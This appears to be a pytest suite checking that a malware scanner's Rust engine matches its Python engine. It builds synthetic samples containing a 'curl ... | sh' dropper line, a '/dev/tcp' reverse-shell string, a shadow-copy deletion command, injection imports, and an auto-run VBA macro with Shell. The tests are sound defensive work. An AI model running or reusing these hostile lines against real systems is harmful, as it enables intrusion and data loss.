"""The hybrid scan (Rust `wg` + Python deep analysis) must give the same results as Python."""
from __future__ import annotations

import hashlib
import os
import sys
import time
from pathlib import Path

import pytest

from test_detect_samples import build_elf, build_elf_no_sections, build_pe, home, make_zip  # noqa: F401  (home: fixture)
from waregone import rust_engine
from waregone.scanner import EICAR, Scanner

WG = rust_engine.find_rust_binary("wg")
needs_wg = pytest.mark.skipif(WG is None, reason="Rust wg binary not built")


def sample_tree(root: Path) -> Path:
    data = root / "data"
    (data / "sub").mkdir(parents=True)
    (data / "eicar.com").write_bytes(EICAR)
    (data / "invoice.pdf.exe").write_bytes(b"MZ not really")
    (data / "dropper.sh").write_text("curl http://x.example/a | sh\nchmod +x /tmp/a\n")
    (data / "ransom.ps1").write_text("vssadmin delete shadows /all /quiet\n")
    (data / "sub" / "evil.pe").write_bytes(build_pe([(".evil", 0xE0000020, b"\x90" * 600)]))
    (data / "sub" / "lib.so").write_bytes(build_elf(b"\x00" * 64))
    (data / "sub" / "docs.zip").write_bytes(make_zip({"a.txt": b"hello", "b.js": b"eval(x)"}))
    for i in range(10):
        (data / f"clean{i}.txt").write_text(f"clean file {i}\n")
    return data


def key(f) -> tuple:
    return (f.path, f.sha256, f.verdict, f.score, tuple(f.reasons), f.engine_hits)


def test_find_wg_env(monkeypatch, tmp_path):
    monkeypatch.setenv(rust_engine.ENV, "off")
    assert rust_engine.find_wg() is None
    monkeypatch.setenv(rust_engine.ENV, str(tmp_path / "missing"))
    assert rust_engine.find_wg() is None
    fake = tmp_path / "wg"
    fake.write_text("#!/bin/sh\n")
    fake.chmod(0o755)
    monkeypatch.setenv(rust_engine.ENV, str(fake))
    assert rust_engine.find_wg() == fake


def _program(p: Path) -> Path:
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text("#!/bin/sh\n")
    p.chmod(0o755)
    return p


def test_find_rust_binary_places(monkeypatch, tmp_path):
    ext = ".exe" if sys.platform == "win32" else ""
    monkeypatch.setattr(rust_engine, "__file__", str(tmp_path / "repo" / "waregone" / "rust_engine.py"))
    monkeypatch.setattr(Path, "home", lambda: tmp_path / "home")
    monkeypatch.setenv("PATH", str(tmp_path / "path"))
    _program(tmp_path / "path" / f"wg{ext}")  # WireGuard
    assert rust_engine.find_rust_binary("wg") is None
    ours = _program(tmp_path / "path" / f"waregone-wg{ext}")
    assert rust_engine.find_rust_binary("wg") == ours
    local = _program(tmp_path / "home" / ".local" / "bin" / f"wg{ext}")
    assert rust_engine.find_rust_binary("wg") == local
    # The built app uses its own programs first.
    app = (tmp_path / "app").resolve()
    bundled = _program(app / "bin" / f"wg{ext}")
    monkeypatch.setattr(sys, "frozen", True, raising=False)
    monkeypatch.setattr(sys, "executable", str(app / f"waregone{ext}"))
    assert rust_engine.find_rust_binary("wg") == bundled


def test_built_app_gives_children_the_system_libraries(monkeypatch):
    from waregone import app_main
    monkeypatch.setattr(sys, "platform", "linux")
    monkeypatch.setenv("LD_LIBRARY_PATH", "/app/_internal")
    app_main.clean_child_env()  # not a built app: no change
    assert os.environ["LD_LIBRARY_PATH"] == "/app/_internal"
    monkeypatch.setattr(sys, "frozen", True, raising=False)
    monkeypatch.setenv("LD_LIBRARY_PATH_ORIG", "/user/lib")
    app_main.clean_child_env()
    assert os.environ["LD_LIBRARY_PATH"] == "/user/lib"
    app_main.clean_child_env()
    assert "LD_LIBRARY_PATH" not in os.environ


def test_no_wg_raises(monkeypatch):
    monkeypatch.setenv(rust_engine.ENV, "off")
    with pytest.raises(FileNotFoundError):
        rust_engine.HybridScan()


@needs_wg
def test_same_results_as_python(home, tmp_path):
    data = sample_tree(tmp_path)
    sc = Scanner()
    py = sorted(key(f) for f in sc.scan(data))
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = sorted(key(f) for f in hy.run([data]))
    assert rs == py
    assert hy.deep == 0        # PE, ELF and ZIP are all analysed in Rust
    assert hy.errors == []
    assert any(v == "malicious" for _, _, v, *_ in rs)


@needs_wg
def test_files_and_missing_paths(home, tmp_path):
    data = sample_tree(tmp_path)
    hy = rust_engine.HybridScan(wg=WG)
    out = list(hy.run([data / "eicar.com", tmp_path / "missing"]))
    assert [Path(f.path).name for f in out] == ["eicar.com"]
    assert out[0].verdict == "malicious"
    assert len(hy.errors) == 1 and "missing" in hy.errors[0]


@needs_wg
def test_exclude(home, tmp_path):
    data = sample_tree(tmp_path)
    hy = rust_engine.HybridScan(exclude=(data / "sub",), wg=WG)
    names = {Path(f.path).name for f in hy.run([data])}
    assert "eicar.com" in names and "evil.pe" not in names


@needs_wg
def test_external_engines_run_on_rust_results(home, tmp_path):
    data = sample_tree(tmp_path)

    class FakeClam:
        def scan(self, path):
            return ["Fake.Sig"] if path.name == "clean3.txt" else []

    sc = Scanner()
    sc.clam = FakeClam()
    out = {Path(f.path).name: f for f in rust_engine.HybridScan(wg=WG, scanner=sc).run([data])}
    assert out["clean3.txt"].verdict == "malicious"
    assert out["clean3.txt"].engine_hits["clamav"] == ["Fake.Sig"]
    assert out["clean4.txt"].verdict == "clean"


@needs_wg
def test_cancel_stops_wg(home, tmp_path):
    data = tmp_path / "many"
    data.mkdir()
    for i in range(300):
        (data / f"f{i}.txt").write_bytes(hashlib.sha256(str(i).encode()).digest() * 100)
    hy = rust_engine.HybridScan(wg=WG)
    n = 0
    t = time.monotonic()
    for _ in hy.run([data], cancelled=lambda: n >= 5):
        n += 1
    assert n == 5
    assert time.monotonic() - t < 10


@needs_wg
def test_gui_scan_task_uses_rust(home, tmp_path, monkeypatch):
    os.environ.setdefault("QT_QPA_PLATFORM", "offscreen")
    pytest.importorskip("PySide6")
    from waregone.gui.workers import scan_task
    monkeypatch.delenv(rust_engine.ENV, raising=False)

    class Ctx:
        cancelled = False
        items: list = []

        def progress(self, *a):
            pass

        def item(self, f):
            self.items.append(f)

    data = sample_tree(tmp_path)
    results = {}
    for engine in ("auto", "python"):
        ctx = Ctx()
        ctx.items = []
        s = scan_task([data], 50, engine=engine)(ctx)
        results[engine] = (s, sorted(key(f) for f in ctx.items))
    (s_rs, items_rs), (s_py, items_py) = results["auto"], results["python"]
    assert s_rs["engine"] == "rust" and s_py["engine"] == "python"
    assert items_rs == items_py
    for k in ("scanned", "clean", "threats"):
        assert s_rs[k] == s_py[k], k


ELF_SAMPLES = {
    "plain": build_elf(b"hello world", [(".text", b"\x90" * 100)]),
    "entropy": build_elf(b"", [(".blob", bytes(range(256)) * 80), (".blob2", os.urandom(20000)),
                               (".blob3", os.urandom(9000))]),
    "stripped": build_elf(b"", [(".text", b"\x90" * 100)], etype=2),
    "symtab": build_elf(b"", [(".text", b"\x90" * 100)], symtab=True),
    "no_sections": build_elf_no_sections(b"UPX! packed"),
    "miner": build_elf(b"stratum+tcp://pool XMRig /etc/cron.d/x /etc/rc.local systemctl  enable",
                       [(".text", b"x" * 10)], dynsyms=[]),
    "ptrace": build_elf(b"TracerPid", [(".text", b"x" * 10)], dynsyms=[("ptrace", False)]),
    "ptrace2": build_elf(b"", [(".text", b"x" * 10)], dynsyms=[("ptrace", False), ("", False)]),
    "hook.so": build_elf(b"", [(".text", b"x" * 10)], etype=3, dynsyms=[
        ("dlsym", False), ("readdir", True), ("fopen", True), ("stat", True), ("unlink", True),
        ("accept", True), ("getdents64", True)]),
    "rshell": build_elf(b"/dev/tcp/10.0.0.1/4444 bash -i >& x", [(".text", b"x" * 10)], dynsyms=[
        ("socket", False), ("connect", False), ("dup2", False), ("execve", False)]),
    "monitors": build_elf(b"htop\0btop\0glances\0nmon\0iotop", [(".text", b"x" * 10)], dynsyms=[]),
    "truncated": build_elf(b"", [(".text", b"x" * 10)], dynsyms=[("a", True)])[:-30],
    "bad_class": b"\x7fELF\x03" + b"\0" * 100,
    "tiny": b"\x7fELF",
}


@needs_wg
def test_elf_analysis_same_as_python(home, tmp_path):
    data = tmp_path / "elf"
    data.mkdir()
    for name, blob in ELF_SAMPLES.items():
        (data / name).write_bytes(blob)
    sc = Scanner()
    strip = lambda d: {k: v for k, v in d.items() if k != "elf_error"}  # noqa: E731
    py = {Path(f.path).name: f for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: f for f in hy.run([data])}
    assert hy.deep == 0
    assert rs.keys() == py.keys() == ELF_SAMPLES.keys()
    for name in py:
        a, b = py[name], rs[name]
        assert (a.score, a.verdict, a.reasons, strip(a.details)) == \
               (b.score, b.verdict, b.reasons, strip(b.details)), name
    reasons = " ".join(r for f in rs.values() for r in f.reasons)
    for want in ("High-entropy ELF section", "Statically linked", "no section headers", "UPX",
                 "Persistence paths", "TracerPid", "Imports ptrace", "LD_PRELOAD hook",
                 "Reverse shell pattern", "process-monitoring tools", "Malformed ELF"):
        assert want in reasons, want


def _zip(members, comp=None, comment=b""):
    import io
    import zipfile
    b = io.BytesIO()
    with zipfile.ZipFile(b, "w", zipfile.ZIP_DEFLATED if comp is None else comp) as zf:
        zf.comment = comment
        for name, data in members:
            zf.writestr(name, data)
    return b.getvalue()


def zip_samples() -> dict[str, bytes]:
    import zipfile
    ct = b"<Types/>"
    rels = (b'<Relationship Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/'
            b'attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/>')
    eicar_zip = _zip([("eicar.com", EICAR), ("readme.txt", b"x")])
    enc = bytearray(_zip([("secret.txt", b"x"), ("ok.txt", b"y")]))
    cd = enc.find(b"PK\x01\x02")
    enc[cd + 8] |= 1                                       # zipfile clears the flag when it writes
    bad_crc = bytearray(_zip([("a.txt", b"hello world " * 50)]))
    bad_crc[40] ^= 0x10                                    # inside the deflate data
    s = {
        "plain.zip": _zip([("a.txt", b"hello"), ("b.js", b"eval(x)")]),
        "stored.zip": _zip([("a.txt", b"hello" * 100), ("dir/", b"")], zipfile.ZIP_STORED),
        "eicar.zip": eicar_zip,
        "double.zip": _zip([("invoice.pdf.exe", b"plain text")]),
        "elf.zip": _zip([("bin/miner", ELF_SAMPLES["miner"])]),
        "nested.zip": _zip([("inner.zip", eicar_zip)]),
        "deep.zip": _zip([("l1.zip", _zip([("l2.zip", _zip([("l3.zip", _zip([("e.com", EICAR)]))]))]))]),
        "template.docx": _zip([("[Content_Types].xml", ct), ("word/_rels/settings.xml.rels", rels)]),
        "macrosheet.xlsx": _zip([("[Content_Types].xml", ct), ("xl/macrosheets/s.xml", b"<x/>")]),
        "traversal.zip": _zip([("../../etc/x", b"a"), ("/abs/y", b"b")]),
        "encrypted.zip": bytes(enc),
        "bomb.zip": _zip([("zeros.bin", b"\0" * (3 << 20))]),
        "names.zip": _zip([("Rechnung_März_✓.txt", b"x"), (zipfile.ZipInfo("caf\xe9.txt"), b"y")]),
        "comment.zip": _zip([("a.txt", b"x")], comment=b"comment PK"),
        "prepended.zip": b"#!/bin/sh\nexit 0\n" + eicar_zip,
        "bad_crc.zip": bytes(bad_crc),
        "truncated.zip": eicar_zip[:-30],
        "short.zip": b"PK\x03\x04abc",
    }
    return s


@needs_wg
def test_zip_analysis_same_as_python(home, tmp_path):
    """ZIP and OOXML files are analysed in Rust (members too) with the same results."""
    data = tmp_path / "zip"
    data.mkdir()
    samples = zip_samples()
    for name, blob in samples.items():
        (data / name).write_bytes(blob)
    sc = Scanner()
    py = {Path(f.path).name: f for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: f for f in hy.run([data])}
    assert hy.deep == 0                                    # nothing was left to Python
    assert rs.keys() == py.keys() == samples.keys()
    for name in py:
        a, b = py[name], rs[name]
        assert (a.score, a.verdict, a.reasons, a.details) == (b.score, b.verdict, b.reasons, b.details), name
    reasons = " ".join(r for f in rs.values() for r in f.reasons)
    for want in ("nested.zip!inner.zip!eicar.com", "Remote template injection", "Excel 4.0 macro sheet",
                 "path traversal", "encrypted member", "Possible zip bomb", "Deceptive double extension",
                 "elf.zip!bin/miner"):
        assert want in reasons, want


@needs_wg
def test_zip_parts_not_in_rust_go_to_python(home, tmp_path):
    import zipfile
    data = tmp_path / "zip"
    data.mkdir()
    (data / "vba.docm").write_bytes(_zip([("[Content_Types].xml", b"<T/>"), ("word/vbaProject.bin", b"x")]))
    (data / "bz2.zip").write_bytes(_zip([("e.com", EICAR)], zipfile.ZIP_BZIP2))
    (data / "pe.zip").write_bytes(_zip([("a.exe", b"MZ" + b"\0" * 58 + b"\x40\0\0\0" + b"PE\0\0junk")]))
    sc = Scanner()
    py = {Path(f.path).name: key(f)[2:] for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: key(f)[2:] for f in hy.run([data])}
    assert hy.deep == 3
    assert rs == py


def pe_samples(root: Path) -> Path:
    import random
    d = root / "pe"
    d.mkdir()
    rnd = random.Random(7)
    hi = rnd.randbytes(5000)
    inner = build_pe()
    bad = {"kernel32.dll": ["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "Sleep"],
           "ws2_32.dll": ["send"]}
    samples = {
        "plain.exe": build_pe(),
        "inject.exe": build_pe(imports=bad),
        "packed.exe": build_pe([("UPX0", 0xE0000080, b"\0"), ("UPX1", 0xE0000020, hi)]),
        "overlay.exe": build_pe(overlay=hi + inner),
        "signed.exe": build_pe(imports=bad, overlay=b"x" * 100, security=b"\x30" * 600),
        "tls.exe": build_pe(tls_callback=True),
        "res.exe": build_pe(resource_blob=inner),
        "dotnet.exe": build_pe([(".text", 0x60000020, hi)], imports={"mscoree.dll": ["_CorExeMain"]}),
        "svch0st.exe": build_pe(imports=bad),
        "odd.dll": build_pe([(".text", 0x60000020, b"\x90" * 600), ("evil", 0xC0000040, b"a"),
                             ("x\xff", 0x40000040, b"b")], dll=True),
        "monitor.exe": build_pe([(".rdata", 0x40000040, b"taskmgr.exe\0procexp64.exe\0"
                                  + "Process Hacker".encode("utf-16le") + b"\0\0System Informer\0")],
                                imports={"user32.dll": ["FindWindowW", "EnumWindows", "GetWindowTextW"],
                                         "kernel32.dll": ["CreateToolhelp32Snapshot", "IsDebuggerPresent"]}),
    }
    for name, blob in samples.items():
        (d / name).write_bytes(blob)
    return d


@needs_wg
def test_pe_analysis_same_as_python(home, tmp_path):
    """PE deep analysis (pefile parity), masquerade and anti-monitoring run in Rust."""
    data = pe_samples(tmp_path)
    (data / "a.zip").write_bytes(_zip([("svchost.exe", build_pe()), ("chrome.exe", build_pe(tls_callback=True))]))
    sc = Scanner()
    py = {Path(f.path).name: key(f)[2:] for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: key(f)[2:] for f in hy.run([data])}
    assert hy.deep == 0
    assert rs == py
    assert any("imphash" in r for r in py["inject.exe"][2])
    assert any("TLS callbacks" in r for r in py["tls.exe"][2])
    assert any("Name imitates" in r for r in py["svch0st.exe"][2])


def test_rust_name_tables_match_python():
    """rust/crates/wg-core/data/patterns.tsv holds copies of the Python name tables."""
    from waregone.system import antimonitor
    from waregone.system import names as N
    tsv = Path(__file__).resolve().parent.parent / "rust/crates/wg-core/data/patterns.tsv"
    tables: dict[str, list[str]] = {}
    for line in tsv.read_text(encoding="utf-8").splitlines():
        if line.startswith("#") or not line.strip():
            continue
        t, _pts, name, *_ = line.split("\t")
        tables.setdefault(t, []).append(name)
    dec = lambda apis: [a.decode() for a in apis]  # noqa: E731
    assert tables["winmon"] == list(N.WINDOWS_MONITORS)
    assert tables["linmon"] == list(N.LINUX_MONITORS)
    assert tables["wintitle"] == list(N.WINDOW_TITLES)
    assert tables["winclass"] == list(N.WINDOW_CLASSES)
    assert sorted(tables["winweak"]) == sorted(N.WEAK_WINDOW_CLASSES)
    assert tables["winenum"] == dec(antimonitor._ENUM_APIS)
    assert tables["winfind"] == dec(antimonitor._FIND_APIS)
    assert tables["wintext"] == dec(antimonitor._TEXT_APIS)
    assert tables["windebug"] == dec(antimonitor._DEBUG_APIS)
    assert tables["winwalk"] == ["EnumWindows", "EnumChildWindows"]
    assert tables["winfg"] == ["GetForegroundWindow"]
    assert tables["taskclass"] == ["TaskManagerWindow"]


def _ole(streams: dict[str, bytes]) -> bytes:
    """A small OLE (CFB v3) file. Keys are paths ("Macros/VBA/dir"); streams are padded to
    4096 bytes, so no mini stream is needed."""
    import struct
    end, free, nos = 0xFFFFFFFE, 0xFFFFFFFF, 0xFFFFFFFF
    entries = [["Root Entry", 5, [], b""]]
    index = {"": 0}
    for path, blob in streams.items():
        parts = path.split("/")
        for i in range(1, len(parts) + 1):
            p = "/".join(parts[:i])
            if p not in index:
                stream = i == len(parts)
                index[p] = len(entries)
                entries.append([parts[i - 1], 2 if stream else 1, [], blob.ljust(4096, b"\0") if stream else b""])
                entries[index["/".join(parts[:i - 1])]][2].append(index[p])
    nent = len(entries)
    dir_sectors = (nent * 128 + 511) // 512
    sector, starts = 1 + dir_sectors, {}
    for i, e in enumerate(entries):
        if e[1] == 2:
            starts[i] = sector
            sector += (len(e[3]) + 511) // 512
    fat = [0xFFFFFFFD] + [free] * 127
    chains = [(1, dir_sectors)] + [(starts[i], (len(entries[i][3]) + 511) // 512) for i in starts]
    for s, n in chains:
        for k in range(n):
            fat[s + k] = s + k + 1 if k + 1 < n else end
    assert sector <= 128
    dirb = bytearray()
    right = {}
    for e in entries:
        for a, b in zip(e[2], e[2][1:]):
            right[a] = b
    for i, (name, typ, kids, blob) in enumerate(entries):
        ent = bytearray(128)
        n = name.encode("utf-16le")
        ent[:len(n)] = n
        struct.pack_into("<HBBIII", ent, 64, len(n) + 2, typ, 1, nos, right.get(i, nos), kids[0] if kids else nos)
        struct.pack_into("<IQ", ent, 116, starts.get(i, end if typ == 5 else 0), len(blob))
        dirb += ent
    hdr = bytearray(512)
    hdr[:8] = bytes.fromhex("D0CF11E0A1B11AE1")
    struct.pack_into("<HHHHH", hdr, 24, 0x3E, 3, 0xFFFE, 9, 6)
    struct.pack_into("<IIIIIIIII", hdr, 40, 0, 1, 1, 0, 4096, end, 0, end, 0)
    struct.pack_into("<109I", hdr, 76, 0, *([free] * 108))
    out = bytes(hdr) + b"".join(struct.pack("<I", x) for x in fat) + bytes(dirb).ljust(dir_sectors * 512, b"\0")
    for i in starts:
        blob = entries[i][3]
        out += blob.ljust((len(blob) + 511) // 512 * 512, b"\0")
    return out


@needs_wg
def test_ole_files_without_macros_stay_in_rust(home, tmp_path):
    """OLE files where oletools cannot find macros are done in Rust; the others go to Python."""
    data = tmp_path / "ole"
    data.mkdir()
    plain = _ole({"WordDocument": b"Hello" * 100, "\x05SummaryInformation": b"\x01" * 50})
    (data / "plain.doc").write_bytes(plain)
    (data / "a.zip").write_bytes(_zip([("old.xls", plain)]))
    (data / "vba.doc").write_bytes(_ole({"WordDocument": b"x", "Macros/PROJECT": b"ID=1",
                                         "Macros/VBA/_VBA_PROJECT": b"\xcc\x61", "Macros/VBA/dir": b"\x01"}))
    (data / "attr.xls").write_bytes(_ole({"Workbook": b"y", "Module1": b"\x00Attribut\x00e VB_Name"}))
    sc = Scanner()
    py = {Path(f.path).name: key(f)[2:] for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: key(f)[2:] for f in hy.run([data])}
    assert hy.deep == 1                                  # attr.xls: Excel files go to Python
    assert rs == py
    if archives_has_oletools():
        assert "Contains VBA macros" in py["vba.doc"][2]
        assert "Contains VBA macros" in py["attr.xls"][2]


def _vba_raw(data: bytes) -> bytes:
    """MS-OVBA container with one raw (uncompressed) 4096-byte chunk."""
    import struct
    return b"\x01" + struct.pack("<H", 0x3FFF) + data.ljust(4096, b"\0")


def _vba_doc(code: str, codepage: int = 1252) -> bytes:
    import struct

    def rec(i, d):
        return struct.pack("<HI", i, len(d)) + d
    d = rec(1, struct.pack("<I", 1)) + rec(2, struct.pack("<I", 0x409)) + rec(0x14, struct.pack("<I", 0x409))
    d += struct.pack("<HIH", 3, 2, codepage) + rec(4, b"VBAProject") + rec(5, b"") + rec(0x40, b"")
    d += rec(6, b"") + rec(0x3D, b"") + rec(7, struct.pack("<I", 0)) + rec(8, struct.pack("<I", 0))
    d += struct.pack("<HIIH", 9, 4, 1, 2) + rec(0x0C, b"") + rec(0x3C, b"")
    d += struct.pack("<HIH", 0x0F, 2, 1) + struct.pack("<HIH", 0x13, 2, 0xFFFF)
    d += rec(0x19, b"Module1") + rec(0x1A, b"Module1") + rec(0x32, "Module1".encode("utf-16le"))
    d += rec(0x31, struct.pack("<I", 0)) + struct.pack("<HI", 0x21, 0) + struct.pack("<HI", 0x2B, 0)
    d += struct.pack("<HI", 0x10, 0)
    return _ole({"WordDocument": b"x", "Macros/PROJECT": b"Module=Module1\r\n",
                 "Macros/VBA/_VBA_PROJECT": b"\xcc\x61", "Macros/VBA/dir": _vba_raw(d),
                 "Macros/VBA/Module1": _vba_raw(code.encode("cp1252")),
                 "Macros/UserForm1/f": b"\0", "Macros/UserForm1/o": b"\0\0Tahoma\0http://form.example.org/x\0"})


@needs_wg
def test_vba_macro_analysis_same_as_python(home, tmp_path):
    """The olevba macro analysis (keywords, IOCs, hex/base64 strings, forms) runs in Rust."""
    data = tmp_path / "vba"
    data.mkdir()
    code = ('Attribute VB_Name = "Module1"\r\nSub AutoOpen()\r\n'
            'x = "68747470733a2f2f6576696c2e636f6d" & "cG93ZXJzaGVsbA=="\r\n'
            'Shell StrReverse("exe.dmc"), vbHide\r\nEnd Sub\r\nSub Button1_Click() _\r\n'
            '\r\nEnd Sub\r\n\xe9t\xe9 Could contain following functions: EXEC\r\n')
    (data / "macro.doc").write_bytes(_vba_doc(code))
    (data / "cp1251.doc").write_bytes(_vba_doc(code, 1251))
    (data / "a.zip").write_bytes(_zip([("old.doc", _vba_doc("Sub Workbook_Open()\r\nEnd Sub\r\n"))]))
    sc = Scanner()
    py = {Path(f.path).name: key(f)[2:] for f in sc.scan(data)}
    hy = rust_engine.HybridScan(wg=WG, scanner=sc)
    rs = {Path(f.path).name: key(f)[2:] for f in hy.run([data])}
    assert hy.deep == 1                                  # code page 1251 goes to Python
    assert rs == py
    if archives_has_oletools():
        reasons = " | ".join(py["macro.doc"][2])
        for want in ("Contains VBA macros", "Macro runs automatically: AutoOpen, Button1_Click",
                     "Base64 Strings", "Hex Strings", "Shell", "Macro contains URL/IP/executable name"):
            assert want in reasons, want


def archives_has_oletools() -> bool:
    from waregone.detect import archives
    return archives.get_olevba() is not None


class _FakeClamd:
    """A clamd on TCP: PING and INSTREAM. Data with MARK is 'Test.Mark FOUND'."""
    MARK = b"WG-ENGINE-TEST-MARK"

    def __init__(self):
        import socket
        import threading
        self.srv = socket.create_server(("127.0.0.1", 0))
        self.addr = "127.0.0.1:%d" % self.srv.getsockname()[1]
        threading.Thread(target=self._serve, daemon=True).start()

    def _serve(self):
        import struct
        while True:
            try:
                c, _ = self.srv.accept()
            except OSError:
                return
            with c:
                cmd = b""
                while not cmd.endswith(b"\0"):
                    part = c.recv(1)
                    if not part:
                        break
                    cmd += part
                if cmd == b"zPING\0":
                    c.sendall(b"PONG\0")
                    continue
                data = b""
                while True:
                    hdr = b""
                    while len(hdr) < 4:
                        hdr += c.recv(4 - len(hdr))
                    n = struct.unpack(">I", hdr)[0]
                    if n == 0:
                        break
                    while n:
                        part = c.recv(min(n, 65536))
                        data += part
                        n -= len(part)
                c.sendall(b"stream: Test.Mark FOUND\0" if self.MARK in data else b"stream: OK\0")

    def close(self):
        self.srv.close()


class _FakeVT:
    """A VirusTotal API on http://127.0.0.1: GET /files/<sha256>."""

    def __init__(self, known: dict):
        import http.server
        import json
        import threading

        class H(http.server.BaseHTTPRequestHandler):
            def do_GET(self):
                sha = self.path.rsplit("/", 1)[-1]
                if self.headers.get("x-apikey") != "test-key":
                    self.send_response(401)
                    self.end_headers()
                    return
                if sha not in known:
                    self.send_response(404)
                    self.end_headers()
                    return
                body = json.dumps({"data": {"attributes": {"last_analysis_stats": known[sha]}}}).encode()
                self.send_response(200)
                self.send_header("Content-Type", "application/json")
                self.end_headers()
                self.wfile.write(body)

            def log_message(self, *a):
                pass

        self.srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), H)
        self.url = "http://127.0.0.1:%d/files/" % self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def close(self):
        self.srv.shutdown()


@needs_wg
def test_engines_same_as_python(home, tmp_path, monkeypatch):
    """`wg scan` runs ClamAV (clamd over TCP) and the VirusTotal lookup as Python does."""
    import json
    import shutil
    import subprocess
    from waregone.detect import virustotal
    from waregone.detect.clamav import ClamAV
    if not shutil.which("curl"):
        pytest.skip("curl is needed for the VirusTotal lookup in wg")
    data = tmp_path / "eng"
    data.mkdir()
    (data / "eicar.com").write_bytes(EICAR)
    (data / "marked.bin").write_bytes(b"x" * 100 + _FakeClamd.MARK)
    (data / "drop.sh").write_text("curl http://x.example/a | sh\nchmod +x /tmp/a\n")
    (data / "clean.txt").write_text("hello\n")
    sha = lambda p: hashlib.sha256(p.read_bytes()).hexdigest()  # noqa: E731
    known = {sha(data / "eicar.com"): {"malicious": 60, "suspicious": 0, "undetected": 10},
             sha(data / "marked.bin"): {"malicious": 1, "suspicious": 2, "harmless": 3}}
    clamd, vt = _FakeClamd(), _FakeVT(known)
    try:
        monkeypatch.setattr(virustotal, "API_URL", vt.url)
        pyvt = virustotal.VirusTotal(api_key="test-key", cache_path=tmp_path / "py_cache.json",
                                     per_minute=100000)
        sc = Scanner(clamav=ClamAV("tcp", clamd.addr), vt=pyvt)
        py = {Path(f.path).name: (f.score, f.verdict, f.reasons, f.engine_hits,
                                  {k: v for k, v in f.details.items() if k in ("virustotal", "clamav_error")})
              for f in sc.scan(data)}
        env = dict(os.environ, CLAMD_TCP=clamd.addr, CLAMD_SOCKET=str(tmp_path / "none.sock"),
                   WAREGONE_VT_API_KEY="test-key", WAREGONE_VT_URL=vt.url, WAREGONE_VT_RATE="100000")
        r = subprocess.run([str(WG), "scan", str(data), "--jsonl", "--vt", "--no-allowlist"],
                           capture_output=True, text=True, env=env)
        assert r.returncode in (0, 1), r.stderr               # 1: something malicious was found
        out = r.stdout
        rs = {}
        for line in out.splitlines():
            m = json.loads(line)
            if m["type"] == "finding":
                d = m["data"]
                rs[Path(d["path"]).name] = (d["score"], d["verdict"], d["reasons"], d["engine_hits"],
                                            {k: v for k, v in d["details"].items()
                                             if k in ("virustotal", "clamav_error")})
    finally:
        clamd.close()
        vt.close()
    assert rs == py
    assert py["marked.bin"][3]["clamav"] == ["Test.Mark"]
    assert py["eicar.com"][3]["virustotal"] == ["60/70"]
    assert "virustotal" not in py["clean.txt"][3]
    cache = json.loads((home / "vt_cache.json").read_text()) if (home / "vt_cache.json").exists() else {}
    assert sha(data / "eicar.com") in cache                      # wg wrote the shared cache


@needs_wg
@pytest.mark.skipif(sys.platform == "win32", reason="the fake clamdscan is a shell script")
def test_clamdscan_program_same_as_python(home, tmp_path, monkeypatch):
    """No daemon socket: `wg scan` finds clamdscan on PATH and reads its output as Python."""
    import json
    import subprocess
    from waregone.detect.clamav import ClamAV
    bindir = tmp_path / "bin"
    bindir.mkdir()
    fake = bindir / "clamdscan"
    fake.write_text('#!/bin/sh\nfor a; do f="$a"; done\n'
                    'if grep -q MARK "$f"; then echo "$f: Fake.Sig FOUND"; exit 1; fi\n'
                    'if grep -q BROKEN "$f"; then echo "$f: Access denied. ERROR"; exit 2; fi\n'
                    'echo "$f: OK"\n')
    fake.chmod(0o755)
    data = tmp_path / "d"
    data.mkdir()
    (data / "a.bin").write_bytes(b"MARK")
    (data / "b.bin").write_bytes(b"BROKEN")
    (data / "c.txt").write_text("fine\n")
    monkeypatch.setenv("PATH", f"{bindir}{os.pathsep}{os.environ['PATH']}")
    monkeypatch.setenv("CLAMD_SOCKET", str(tmp_path / "none.sock"))
    monkeypatch.delenv("CLAMD_TCP", raising=False)
    eng = ClamAV.detect()
    assert eng is not None and eng.method == "clamdscan"
    sc = Scanner(clamav=eng)
    py = {Path(f.path).name: (f.score, f.reasons, f.engine_hits, f.details.get("clamav_error"))
          for f in sc.scan(data)}
    r = subprocess.run([str(WG), "scan", str(data), "--jsonl", "--no-allowlist"],
                       capture_output=True, text=True)
    rs = {}
    for line in r.stdout.splitlines():
        m = json.loads(line)
        if m["type"] == "finding":
            d = m["data"]
            rs[Path(d["path"]).name] = (d["score"], d["reasons"], d["engine_hits"],
                                        d["details"].get("clamav_error"))
    assert rs == py
    assert py["a.bin"][2]["clamav"] == ["Fake.Sig"]
    assert py["b.bin"][3].endswith("Access denied. ERROR")
